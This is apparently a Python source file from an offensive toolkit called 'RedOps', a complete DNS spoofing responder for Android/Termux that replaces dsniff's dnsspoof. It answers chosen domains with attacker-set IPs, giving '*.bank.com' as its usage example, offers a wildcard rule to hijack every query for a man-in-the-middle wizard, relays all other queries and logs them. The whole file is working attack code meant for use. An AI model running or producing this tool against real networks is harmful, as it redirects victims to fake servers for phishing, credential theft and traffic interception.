#!/usr/bin/env python3
"""Bundled DNS spoofing responder for RedOps (replaces dsniff's dnsspoof).

Binds UDP/53 (root required on Android), answers configured domains with
chosen IPs and forwards every other query to an upstream resolver, relaying
the real answer back to the client. Queries are logged.

dsniff/dnsspoof is no longer available in Termux repos, so this stdlib-only
engine keeps the DNS-hijack part of the MITM attack alive.

Usage:
  bundled_dnsspoof.py --map "example.com=10.0.0.99,*.bank.com=10.0.0.99"
  bundled_dnsspoof.py --rules rules.txt     # lines: domain=ip, # comments
Options:
  --bind 0.0.0.0  --port 53  --upstream 1.1.1.1  --ttl 60  --quiet
"""

import argparse
import select
import signal
import socket
import struct
import sys
import time

_running = True


def _stop(signum, frame):
    global _running
    _running = False


# ---------------------------------------------------------------------------
# DNS helpers
# ---------------------------------------------------------------------------

def parse_qname(data: bytes, off: int):
    """Decode a DNS qname from a packet. Returns (name, offset_after)."""
    labels = []
    while off < len(data):
        length = data[off]
        if length == 0:
            off += 1
            break
        if length & 0xC0:            # compression pointer (not expected here)
            off += 2
            break
        labels.append(data[off + 1:off + 1 + length].decode("ascii", "replace"))
        off += 1 + length
    return ".".join(labels).lower(), off


def end_of_question(query: bytes) -> int:
    """Offset where the answer section starts (after qname + qtype + qclass)."""
    _, off = parse_qname(query, 12)
    return off + 4


def build_a_response(query: bytes, ip: str, ttl: int = 60):
    """Craft an A-record response answering the query in `query`."""
    tid = query[0:2]
    orig_flags = struct.unpack("!H", query[2:4])[0]
    flags = orig_flags | 0x8180          # QR=1, OP=0, AA=0? set RA too
    qdcount = struct.unpack("!H", query[4:6])[0]
    question = query[12:end_of_question(query)]
    header = tid + struct.pack("!HHHHH", flags, qdcount, 1, 0, 0)
    answer = (b"\xc0\x0c"                       # pointer to qname
              + struct.pack("!HHIH", 1, 1, ttl, 4)   # type A, class IN
              + socket.inet_aton(ip))
    return header + question + answer


def match_domain(name: str, rules: dict):
    """Exact or suffix match; '*.base' patterns match any subdomain of base.

    A '*' rule is a full-hijack fallback (matched last, after the specific
    rules) - used by the MITM wizard to hijack every DNS query automatically.
    """
    for pattern, ip in rules.items():
        if pattern.startswith("*."):
            base = pattern[2:]
            if name == base or name.endswith("." + base):
                return ip
        elif pattern != "*" and (name == pattern
                                 or name.endswith("." + pattern)):
            return ip
    if "*" in rules:
        return rules["*"]
    return None


# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------

def load_rules(args):
    rules = {}
    if args.map:
        for pair in args.map.split(","):
            pair = pair.strip()
            if not pair:
                continue
            if "=" not in pair:
                print(f"[!] bad --map pair (ignored): {pair}", file=sys.stderr)
                continue
            domain, ip = pair.split("=", 1)
            domain = domain.strip().lower().lstrip(".")
            ip = ip.strip()
            try:
                socket.inet_aton(ip)
            except OSError:
                print(f"[!] bad IP for {domain} (ignored)", file=sys.stderr)
                continue
            if domain:
                rules[domain] = ip
    if args.rules:
        try:
            with open(args.rules, "r", encoding="utf-8") as fh:
                for line in fh:
                    line = line.split("#", 1)[0].strip()
                    if not line or "=" not in line:
                        continue
                    domain, ip = line.split("=", 1)
                    rules[domain.strip().lower().lstrip(".")] = ip.strip()
        except OSError as exc:
            print(f"[!] cannot read rules file: {exc}", file=sys.stderr)
    return rules


def main():
    ap = argparse.ArgumentParser(description="RedOps bundled dnsspoof")
    ap.add_argument("--map", help="comma-separated domain=ip pairs")
    ap.add_argument("--rules", help="file with domain=ip lines (# comments)")
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=53)
    ap.add_argument("--upstream", default="1.1.1.1",
                    help="resolver for non-mapped queries")
    ap.add_argument("--ttl", type=int, default=60)
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    rules = load_rules(args)
    if not rules:
        print("[!] no rules loaded (--map/--rules) - all queries forwarded",
              file=sys.stderr)

    signal.signal(signal.SIGINT, _stop)
    signal.signal(signal.SIGTERM, _stop)

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((args.bind, args.port))
    except PermissionError:
        print("[!] root required to bind UDP/53", file=sys.stderr)
        return 4
    except OSError as exc:
        print(f"[!] bind failed: {exc}", file=sys.stderr)
        return 4
    sock.setblocking(False)

    upstream_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    upstream_sock.settimeout(3)

    if not args.quiet:
        print(f"[*] dnsspoof (bundled) on {args.bind}:{args.port}, "
              f"{len(rules)} rule(s), upstream {args.upstream}")
        sys.stdout.flush()

    served = forwarded = 0
    while _running:
        try:
            readable, _, _ = select.select([sock], [], [], 0.5)
        except (OSError, ValueError):
            break
        if not readable:
            continue
        try:
            query, addr = sock.recvfrom(4096)
        except OSError:
            continue
        if len(query) < 17:
            continue
        try:
            name, off = parse_qname(query, 12)
            qtype = struct.unpack("!H", query[off:off + 2])[0]
        except (struct.error, IndexError):
            continue

        spoof_ip = match_domain(name, rules) if qtype == 1 else None
        if spoof_ip:
            try:
                sock.sendto(build_a_response(query, spoof_ip, args.ttl), addr)
                served += 1
                if not args.quiet:
                    print(f"[*] {time.strftime('%H:%M:%S')} {name} A -> "
                          f"SPOOFED {spoof_ip}")
                    sys.stdout.flush()
            except OSError:
                pass
            continue

        # forward to upstream resolver and relay the answer
        try:
            upstream_sock.sendto(query, (args.upstream, 53))
            answer, _ = upstream_sock.recvfrom(4096)
            sock.sendto(answer, addr)
            forwarded += 1
            if not args.quiet:
                print(f"[*] {time.strftime('%H:%M:%S')} {name} "
                      f"type{qtype} -> forwarded")
                sys.stdout.flush()
        except (socket.timeout, OSError):
            if not args.quiet:
                print(f"[*] {time.strftime('%H:%M:%S')} {name} "
                      f"type{qtype} -> upstream timeout", file=sys.stderr)

    sock.close()
    upstream_sock.close()
    if not args.quiet:
        print(f"[*] dnsspoof stopped (spoofed={served}, forwarded={forwarded})")
    return 0


if __name__ == "__main__":
    sys.exit(main())
